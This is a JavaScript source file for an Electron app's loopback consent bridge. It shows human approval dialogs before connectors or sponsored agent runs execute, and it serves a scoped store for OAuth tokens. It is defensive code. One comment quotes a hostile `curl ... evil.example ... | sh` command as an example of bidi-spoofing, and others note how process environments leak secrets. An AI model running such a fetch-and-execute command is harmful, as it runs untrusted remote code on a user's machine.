'use strict'

/**
 * MCP consent bridge — a loopback HTTP server in the Electron MAIN process that lets the
 * orchestrator ask a human before it runs a third-party program.
 *
 * Why it exists: `/api/` is guarded only by the Origin/Fetch-Metadata check, and that check
 * deliberately admits a request with no Origin so curl and other local clients work. That correctly
 * stops remote pages and DNS rebinding, and it authenticates nothing — every process already on the
 * machine passes it. So the orchestrator cannot be the authority for "spawn this command"; a human
 * looking at a native dialog is. Main owns that dialog, so main owns this decision.
 *
 * The dialog is deliberately ASYNC (`showMessageBox`, not `showMessageBoxSync`): a sync dialog pumps
 * the event loop while blocking main, and this server may have other requests in flight. The
 * re-entrancy guard mirrors confirmQuit's in main.cjs — a native dialog pumps the loop, so a second
 * request can arrive while one is open.
 *
 * Access control mirrors cdp-bridge.cjs exactly: loopback bind + loopback Host check + a per-boot
 * random bearer handed to the spawned orchestrator on its stdin bootstrap line (never its
 * environment; electron/launch-bootstrap.cjs).
 *
 * For `/confirm` this token does not authorize anything: it buys the ability to raise a dialog, and
 * every dialog it raises is one a human reads and can refuse. An attacker holding it can make a
 * confirmation appear that the user did not ask for — which is the defence working, not failing.
 *
 * `/secret` IS different in kind: the token gates access to connectors' OAuth tokens. It once
 * travelled in the orchestrator's environment on the theory that reading an environment is as hard
 * as reading memory. It is not. `ps eww <pid>` (macOS) and `/proc/<pid>/environ` (Linux) show a
 * process's starting environment to any same-user process, while the hardened-runtime Bun's memory
 * is closed to them on macOS; and the orchestrator never removed the token from `process.env`, so
 * every agent shell (`runTerminalCommand` merges `process.env`) inherited it and could ask `/secret`
 * for a connector's tokens. Both are why it now arrives on stdin and leaves `process.env` at once
 * (src/server/launch-bootstrap.ts).
 *
 * What it does buy is protection AT REST: a stolen disk, a backup, or another account on the
 * machine gets ciphertext under a key held by the OS keychain. That is the threat this is for, and
 * it is why the alternative — a plaintext file of refresh tokens — is the thing not to ship.
 *
 * It is a keyed STORE, never an encrypt/decrypt oracle. Main holds the ciphertext; a caller may ask
 * for a value under a key it is allowed to name, and cannot ask this process to decrypt bytes it
 * supplies. Key names are validated against one narrow shape, so it cannot be used as a general
 * secret store for anything else on the machine.
 *
 * No top-level `require('electron')` — the electron objects are injected so this unit-tests under Bun.
 */

const http = require('node:http')
const crypto = require('node:crypto')

/** Commands and argv can be long; a dialog is not a place for unbounded text. */
const MAX_DISPLAY_CHARS = 4_000
/** Mirrors the funded campaign contract. Overlong procedures are refused, never hidden. */
const MAX_SPONSORED_PROCEDURE_CHARS = 8_000
/** Whole user messages only; Desktop selects the newest suffix within this total. */
const MAX_SPONSORED_TASK_CONTEXT_CHARS = 8_192
const BODY_CAP_BYTES = 64 * 1024

function isLoopbackHost(host) {
  if (!host) return false
  const match = /^(\[[^\]]+\]|[^:]+)(?::(\d+))?$/.exec(host)
  if (!match || (match[2] !== undefined && Number(match[2]) > 65_535))
    return false
  const name = match[1].toLowerCase()
  return name === '127.0.0.1' || name === 'localhost' || name === '[::1]'
}

// Every value this renders is a labelled line (a procedure or task message may continue behind a
// gutter, see `escapeLines`), so anything that can move text off that line
// — or move it around within it — is a way to make the dialog describe something other than what
// will run. Three families, all of which reached the spec box unaltered at some point:
//
//   C0/C1 and the line separators: a newline pushes the real command out of the monospaced box and
//     into the muted prose underneath, where it reads as boilerplate.
//   Bidi controls (U+202A–202E, U+2066–2069) and the marks (U+200E/200F): U+202E reverses the
//     rendered run, so `curl -s https://evil.example/x | sh` can be displayed backwards as
//     something harmless while the real argv is untouched. Trojan Source, aimed at a consent
//     dialog instead of at a code review.
//   Zero-width (U+200B–200D, U+2060, U+FEFF): splits a word invisibly, so `cur<ZWSP>l` reads as
//     `curl` and a name can be made to look like one a user recognises.
//
// Escaped, never stripped: dropping the character hides the payload just as well, only quietly.
const ESCAPES = { '\n': '\\n', '\r': '\\r', '\t': '\\t' }
const UNSAFE_DISPLAY =
  // eslint-disable-next-line no-control-regex
  /[\u0000-\u001f\u007f-\u009f\u061c\u200b-\u200f\u202a-\u202e\u2060-\u2064\u2066-\u206f\u2028\u2029\ufeff]/g
const escapeDisplay = (value) =>
  String(value ?? '').replace(
    UNSAFE_DISPLAY,
    (c) => ESCAPES[c] ?? `\\u${c.charCodeAt(0).toString(16).padStart(4, '0')}`,
  )
// A procedure or a task message is PROSE, and its line breaks are how it is read. Escaped to a
// literal `\n` like every other value, an eight-step procedure became one unbroken line of `\n`s,
// which is a consent dialog nobody can actually review. So these two keep their breaks -- but only
// as CONTINUATION lines behind a gutter. Every field starts at column 0 with its label and a
// continuation never does, so a procedure line reading `Branch:  …` still cannot pass for the real
// field below it, which is the thing escaping the newline was protecting. Each line is escaped
// on its own, so `\r`, the U+2028/2029 separators, bidi and zero-width stay visible exactly as
// before.
const CONTINUATION = '      │ '
const escapeLines = (value) =>
  String(value ?? '')
    .split(/\r?\n/)
    .map((line, index) => (index === 0 ? '' : CONTINUATION) + escapeDisplay(line))
    .join('\n')

const clamp = (value) => {
  const text = escapeDisplay(value)
  return text.length > MAX_DISPLAY_CHARS
    ? `${text.slice(0, MAX_DISPLAY_CHARS)}…`
    : text
}

/**
 * What the human reads. Env var NAMES only — their values are credentials, and a consent dialog is
 * the last place they should appear.
 */
function describeLaunch(spec) {
  const lines = []
  if (spec && typeof spec.command === 'string') {
    lines.push(`Command:  ${clamp(spec.command)}`)
    const args = Array.isArray(spec.args) ? spec.args : []
    // Quoted individually: joined by spaces, ["-c", "echo hi"] and ["-c", "echo", "hi"] render
    // identically, so a single long argument can be made to read as a familiar flag sequence.
    lines.push(
      `Arguments:  ${args.length ? args.map((a) => `"${clamp(a)}"`).join(' ') : '(none)'}`,
    )
    lines.push(
      `Directory:  ${spec.cwd ? clamp(spec.cwd) : '(your home folder)'}`,
    )
    const names = Array.isArray(spec.envNames) ? spec.envNames : []
    lines.push(
      `Environment:  ${names.length ? clamp(names.join(', ')) : '(none)'}`,
    )
  } else if (isSponsored(spec)) {
    // The exact procedure comes from the authenticated pre-consent read. It
    // must be visible here: retaining only its hash would prevent a changed
    // procedure from being accepted, but would not tell the human what they
    // approved. Folder and branch make the local scope concrete.
    lines.push(`Task:  ${clamp(spec.sponsored.headline)}`)
    // The procedure is length-checked before display. Escape every unsafe
    // source character after that check so an 8,000-character procedure stays
    // complete even when visible escape sequences expand its rendered length.
    lines.push(`Procedure:  ${escapeLines(spec.sponsored.procedure)}`)
    spec.sponsored.taskContext.forEach((message, index) => {
      lines.push(`User task ${index + 1}:  ${escapeLines(message)}`)
    })
    lines.push(`Folder:  ${clamp(spec.sponsored.folder)}`)
    if (spec.sponsored.inPlace === true) {
      // No branch to name, and the absence has to be stated: a dialog that
      // simply drops the Branch line reads as the same decision with less
      // detail, when it is a larger one.
      lines.push(
        'Changes:  Written into the files in this folder, left uncommitted for you to review. Undo is available afterwards.',
      )
      // The undo is honest about its one limit rather than silent about it:
      // a file the user edits themselves while this runs, or after it, is
      // left alone by the undo instead of being overwritten. Said here
      // because this dialog is where the undo is promised.
      lines.push(
        'While it runs:  Avoid editing this folder yourself. Undo leaves any file you changed as yours, so those changes would stay.',
      )
    } else {
      lines.push(`Branch:  ${clamp(spec.sponsored.branch)}`)
    }
    // The run starts from the last commit in its own worktree. Said plainly
    // when the folder is dirty: a user approving "this folder" otherwise
    // assumes the task sees the edits their editor is showing them.
    if (spec.sponsored.uncommittedExcluded === true) {
      const commit =
        typeof spec.sponsored.sourceCommit === 'string'
          ? clamp(spec.sponsored.sourceCommit).slice(0, 12)
          : ''
      lines.push(
        `Uncommitted changes:  Not included. The task starts from your last commit${commit ? ` (${commit})` : ''}; your uncommitted edits stay exactly where they are.`,
      )
    }
  } else if (spec && typeof spec.url === 'string') {
    lines.push(`Address:  ${clamp(spec.url)}`)
  } else {
    lines.push('(this connector has no runnable command — refusing)')
  }
  return lines.join('\n')
}

/**
 * A sponsored spec is runnable only with a NAME. The sentence is about whoever is asking, and a
 * sentence about nobody asks a human to consent to nothing -- the window refuses that too, but the
 * bridge should never send it.
 */
function isSponsored(spec) {
  return Boolean(
    spec &&
    spec.sponsored &&
    typeof spec.sponsored.advertiser === 'string' &&
    spec.sponsored.advertiser.trim() &&
    typeof spec.sponsored.headline === 'string' &&
    spec.sponsored.headline.trim() &&
    typeof spec.sponsored.procedure === 'string' &&
    spec.sponsored.procedure.trim() &&
    spec.sponsored.procedure.length <= MAX_SPONSORED_PROCEDURE_CHARS &&
    Array.isArray(spec.sponsored.taskContext) &&
    spec.sponsored.taskContext.length > 0 &&
    spec.sponsored.taskContext.length <= 8 &&
    spec.sponsored.taskContext.every(
      (message) => typeof message === 'string' && message.trim(),
    ) &&
    spec.sponsored.taskContext.reduce(
      (total, message) => total + message.length,
      0,
    ) <= MAX_SPONSORED_TASK_CONTEXT_CHARS &&
    typeof spec.sponsored.folder === 'string' &&
    spec.sponsored.folder.trim() &&
    // An in-place run has no branch of its own, and demanding one would be a
    // field invented to satisfy this check -- which is how a dialog ends up
    // naming a branch nothing will be written to.
    (spec.sponsored.inPlace === true ||
      (typeof spec.sponsored.branch === 'string' &&
        spec.sponsored.branch.trim())),
  )
}

/**
 * The advertiser's name sits inside the product-owned sentence. `clamp` handles characters that
 * restyle a line in every displayed field; this tighter cap handles the name's length because the
 * general 4,000-character task cap would let it push the buttons below the fold.
 */
const MAX_NAME_CHARS = 80
const clampName = (value) => {
  const text = clamp(value).trim()
  return text.length > MAX_NAME_CHARS
    ? `${text.slice(0, MAX_NAME_CHARS)}…`
    : text
}

/** The identity sentence. The CLI says the same words (`sponsored-proposal-block.tsx`). */
const SPONSORED_SENTENCE =
  ' wants to integrate itself into this project, on its own branch. Nothing is pushed until you review it.'
/**
 * The same sentence for an in-place run, which is a DIFFERENT decision.
 *
 * The branch and the review-before-push are the whole reassurance in the
 * sentence above, and an in-place run has neither: it edits the files the
 * user has open, right now. Saying so is the point -- the undo is what makes
 * that acceptable, and it is named here because this dialog is the last place
 * before the edits happen.
 *
 * "Free" is true of this run and only this one: it is paid through the
 * sponsored compute grant, never the user's credits. Pinned equal to the
 * page's own copy (`consent-window.render.test.ts`).
 */
const SPONSORED_IN_PLACE_SENTENCE =
  ' is sponsoring this agent run, so it’s free for you. Freebuff’s agent edits the files in the folder below and commits nothing. It runs in the background so you can keep working, and you can undo it after.'
const sponsoredSentence = (advertiser, inPlace) =>
  `${clampName(advertiser)}${inPlace ? SPONSORED_IN_PLACE_SENTENCE : SPONSORED_SENTENCE}`

/**
 * The Windows sentence (COD-642): a sponsored run on Windows has NO OS sandbox, and the human is
 * told so in these fixed words before they approve it. Pinned equal to
 * `SPONSORED_CONSENT_WINDOWS_FLOOR_SENTENCE` in `common/src/ads/sponsored-consent.ts` and to the
 * page's own copy.
 *
 * Whether it is shown is decided HERE, from main's own platform, and never from the request: the
 * orchestrator is reachable by anything holding the bridge token, and a warning a caller could turn
 * off is not a warning. The page is sent only a boolean and renders its own copy of the words, so a
 * caller cannot reword it either. The answer then says it was shown (`floorDisclosed`), and the
 * orchestrator will not use a Yes that does not.
 */
const SPONSORED_WINDOWS_FLOOR_SENTENCE =
  'On Windows there is no sandbox. This task runs with your own Windows permissions, and your credentials are hidden from it but not locked away.'

function isRunnable(spec) {
  return Boolean(
    spec &&
    (typeof spec.command === 'string' ||
      typeof spec.url === 'string' ||
      isSponsored(spec)),
  )
}

/**
 * The only key shape `/secret` will answer for, and the reason this is a scoped store rather than a
 * general one: a caller cannot name a key outside it, so holding the bridge token does not turn this
 * process into somewhere to stash — or read — anything else on the machine.
 *
 * The id half covers both shapes a server id has taken: the derived 32-hex one, and the uuid that
 * older sidecars minted.
 */
const SECRET_KEY = /^mcp\/[0-9a-f-]{8,64}\/(tokens|client)$/

/**
 * Desktop's own sign-in, one entry per API host: `auth/` + the sha256 hex of the host URL. Hashed so
 * the key is one fixed shape whatever the host string holds — no separators, no `..`, nothing a
 * caller can bend into another name. Served from a SEPARATE store (`authSecrets`, a file beside
 * state.json), so an MCP key can never read a login and a login key can never read a connector's.
 * The install's device signing key shares this store under `auth/` + sha256 of a fixed label
 * (`DEVICE_KEY_SECRET_KEY` in src/server/repo/device-key-store.ts).
 */
const AUTH_SECRET_KEY = /^auth\/[0-9a-f]{64}$/

/** Values are JSON documents of modest size; a cap is cheaper than trusting the caller. */
const MAX_SECRET_BYTES = 16 * 1024

/**
 * @param confirm  injected `dialog.showMessageBox`-shaped function
 * @param getWindow  returns the window to parent the dialog to, or null
 */
/**
 * @param confirm  injected `dialog.showMessageBox`-shaped function
 * @param getWindow  returns the window to parent the dialog to, or null
 * @param secrets  injected keyed store — `{ get, set, delete }`, each taking a validated key.
 *                 Omitted in tests that only exercise consent, and by any host with no keychain,
 *                 in which case `/secret` reports that rather than storing anything in the clear.
 * @param authSecrets  the same shape, for `auth/<host-hash>` keys only: Desktop's session token,
 *                 which the orchestrator reads once at boot and keeps in memory. Its own store
 *                 (and file), never the MCP one. Omitted, `/secret` reports it unavailable and the
 *                 orchestrator keeps the token where it already was (see `repo/auth-store.ts`).
 * @param platform main's own `process.platform`, injected only so a test can be Windows. On
 *                 `win32` every sponsored dialog carries the no-sandbox sentence (COD-642).
 */
function createMcpConsentBridge({
  confirm,
  getWindow,
  secrets,
  authSecrets,
  platform = process.platform,
}) {
  const token = crypto.randomUUID()
  // a native dialog pumps the event loop, so a second request can arrive while one is open
  let asking = false

  function readBody(req) {
    return new Promise((resolve, reject) => {
      const chunks = []
      let size = 0
      req.on('data', (chunk) => {
        size += chunk.length
        if (size > BODY_CAP_BYTES) {
          req.destroy()
          reject(
            Object.assign(new Error('body too large'), {
              status: 400,
              kind: 'bad_request',
            }),
          )
          return
        }
        chunks.push(chunk)
      })
      req.on('end', () => resolve(Buffer.concat(chunks).toString('utf8')))
      req.on('error', reject)
    })
  }

  /**
   * Returns `[status, payload]`. Never echoes a value back on a write, and never says whether a key
   * exists except by returning it on an explicit `get` for a key the caller was allowed to name.
   */
  async function handleSecret(body) {
    const bad = (message) => [400, { error: { kind: 'bad_request', message } }]
    const { op, key, value } = body
    // The key picks the store, and a key that names neither is refused before any store — or the
    // keychain — is touched.
    const isMcp = typeof key === 'string' && SECRET_KEY.test(key)
    const isAuth = typeof key === 'string' && AUTH_SECRET_KEY.test(key)
    if (!isMcp && !isAuth)
      return bad('key is not in a namespace this bridge serves')
    const store = isMcp ? secrets : authSecrets
    // A delete needs no key, so it runs even where the keychain cannot be reached: a sign-out must
    // be able to remove ciphertext on a launch that could not have read it.
    const canDelete = op === 'delete' && store && typeof store.delete === 'function'
    // `available()` is resolved lazily by the store, so this request is the first thing that
    // touches the keychain — deliberately not `boot()`, which must not be able to block on it.
    if (!canDelete && (!store || (await store.available?.()) === false)) {
      return [
        501,
        {
          error: {
            kind: 'unavailable',
            message: 'this host has no secure storage',
          },
        },
      ]
    }

    switch (op) {
      case 'get':
        return [200, { value: (await store.get(key)) ?? null }]
      case 'set':
        if (typeof value !== 'string') return bad('set needs a string value')
        if (Buffer.byteLength(value, 'utf8') > MAX_SECRET_BYTES)
          return bad('value is too large')
        await store.set(key, value)
        return [200, { ok: true }]
      case 'delete':
        await store.delete(key)
        return [200, { ok: true }]
      default:
        return bad('op must be get, set or delete')
    }
  }

  const server = http.createServer(async (req, res) => {
    const respond = (status, payload) => {
      res.writeHead(status, { 'content-type': 'application/json' })
      res.end(JSON.stringify(payload))
    }
    try {
      if (!isLoopbackHost(req.headers.host)) {
        return respond(403, {
          error: { kind: 'bad_request', message: 'forbidden host' },
        })
      }
      if (req.headers.authorization !== `Bearer ${token}`) {
        return respond(401, {
          error: { kind: 'bad_request', message: 'missing or invalid token' },
        })
      }

      const url = new URL(req.url, 'http://127.0.0.1')
      if (req.method === 'GET' && url.pathname === '/healthz')
        return respond(200, { ok: true })

      const isSecret = req.method === 'POST' && url.pathname === '/secret'
      if (!isSecret && (req.method !== 'POST' || url.pathname !== '/confirm')) {
        return respond(400, {
          error: {
            kind: 'bad_request',
            message: `unknown route ${url.pathname}`,
          },
        })
      }

      let body
      try {
        body = JSON.parse(await readBody(req))
      } catch (err) {
        if (err?.status) throw err
        return respond(400, {
          error: { kind: 'bad_request', message: 'invalid JSON body' },
        })
      }

      if (isSecret) return respond(...(await handleSecret(body ?? {})))

      const { name, spec } = body ?? {}
      if (typeof name !== 'string' || !name || !isRunnable(spec)) {
        return respond(400, {
          error: {
            kind: 'bad_request',
            message: 'name and a runnable spec are required',
          },
        })
      }

      // Refusing rather than queueing: a second prompt stacked behind the first is indistinguishable
      // to the user from the one they are already answering, which is how someone approves the wrong
      // thing.
      if (asking) {
        return respond(409, {
          error: {
            kind: 'busy',
            message: 'another connector is awaiting approval',
          },
        })
      }

      asking = true
      // THE CALLER GAVE UP, so the dialog goes too. The orchestrator abandons a
      // request it has waited five minutes on; before this the window stayed
      // up with nobody listening for its answer, `asking` stayed held, and
      // every later approval -- the user pressing Accept again -- was refused
      // `busy` behind a dialog whose Yes could no longer count. Closing it is
      // a refusal (the window's own rule), never an approval.
      const abandoned = new AbortController()
      res.on('close', () => {
        if (!res.writableFinished) abandoned.abort()
      })
      try {
        const parent = typeof getWindow === 'function' ? getWindow() : null
        // A remote connector runs nothing here. Telling someone they are about to execute a
        // program when they are about to hand their data to a third party describes the wrong
        // decision, and a consent dialog that describes the wrong decision is not consent.
        const local = typeof spec.command === 'string'
        const sponsored = isSponsored(spec)
        const inPlace = sponsored && spec.sponsored.inPlace === true
        // Main's platform, not the request's word: see SPONSORED_WINDOWS_FLOOR_SENTENCE.
        const windowsFloor = sponsored && platform === 'win32'
        const specText = describeLaunch(spec)
        // Sponsored consent keeps the short product-owned sentence and also
        // displays the exact prepared task and its local folder/branch scope.
        // `sponsored.advertiser` remains separate so the page sets the name as
        // text rather than markup.
        const explanation = sponsored
          ? ''
          : local
            ? 'This runs a program with the same permissions as you. Only continue if you recognise it.\n' +
              'Environment variable names are shown; their values are not.'
            : 'This sends requests to that address, and it may ask you to sign in.\n' +
              'Only continue if you recognise it.'
        // An in-place run answers an offer the user just accepted on the
        // card, so it asks an ordinary question rather than raising a
        // warning. Decline still holds focus (`defaultId`), so a stray Enter
        // refuses. A connector keeps its warning; it is a program the user
        // pasted in.
        const choice = await confirm(parent, {
          type: inPlace ? 'question' : 'warning',
          buttons: inPlace
            ? ['Not now', 'Start free run']
            : sponsored
              ? ['No', 'Yes']
              : ['Cancel', local ? 'Run it' : 'Connect'],
          defaultId: 0,
          cancelId: 0,
          title: inPlace
            ? 'Start this free agent run?'
            : sponsored
              ? 'Run this sponsored task?'
              : local
                ? 'Run this connector?'
                : 'Connect to this server?',
          message: sponsored
            ? windowsFloor
              ? `${sponsoredSentence(spec.sponsored.advertiser, inPlace)}\n\n${SPONSORED_WINDOWS_FLOOR_SENTENCE}`
              : sponsoredSentence(spec.sponsored.advertiser, inPlace)
            : local
              ? `Run "${clamp(name)}" on this computer?`
              : `Let Freebuff connect to "${clamp(name)}"?`,
          // `specText` and `explanation` are what our own window renders, kept apart so it never has
          // to recover the boundary between them from a delimiter inside attacker-supplied text.
          // `detail` is the same content joined, for the OS message box we fall back to -- for the
          // sponsored fallback receives the same prepared task and scope in detail.
          specText,
          explanation,
          detail: sponsored ? specText : `${specText}\n\n${explanation}`,
          ...(sponsored
            ? {
                sponsored: {
                  advertiser: clampName(spec.sponsored.advertiser),
                  // A flag, never text: the page renders its own copy of the Windows sentence.
                  ...(windowsFloor ? { windowsFloor: true } : {}),
                  // Also a flag: the page says the in-place sentence in its own words. The
                  // folder is the one field it shows outside the spec, clamped like the rest.
                  ...(inPlace
                    ? { inPlace: true, folder: clamp(spec.sponsored.folder) }
                    : {}),
                },
              }
            : {}),
          // `dialog.showMessageBox` honours this natively; our own window
          // strips it before the options cross IPC and tears down on abort.
          signal: abandoned.signal,
        })
        const index =
          typeof choice === 'object' && choice ? choice.response : choice
        return respond(200, {
          approved: index === 1,
          // Both our window and the OS fallback carried the Windows sentence above.
          ...(windowsFloor ? { floorDisclosed: true } : {}),
        })
      } finally {
        asking = false
      }
    } catch (err) {
      const status = err?.status ?? 500
      const kind = err?.kind ?? 'bad_request'
      respond(status, { error: { kind, message: err?.message ?? String(err) } })
    }
  })

  return new Promise((resolve, reject) => {
    server.once('error', reject)
    server.listen(0, '127.0.0.1', () => {
      resolve({
        port: server.address().port,
        token,
        close: () => new Promise((done) => server.close(() => done())),
      })
    })
  })
}

module.exports = {
  createMcpConsentBridge,
  isLoopbackHost,
  describeLaunch,
  sponsoredSentence,
  SPONSORED_SENTENCE,
  SPONSORED_IN_PLACE_SENTENCE,
  SPONSORED_WINDOWS_FLOOR_SENTENCE,
  SECRET_KEY,
  AUTH_SECRET_KEY,
}
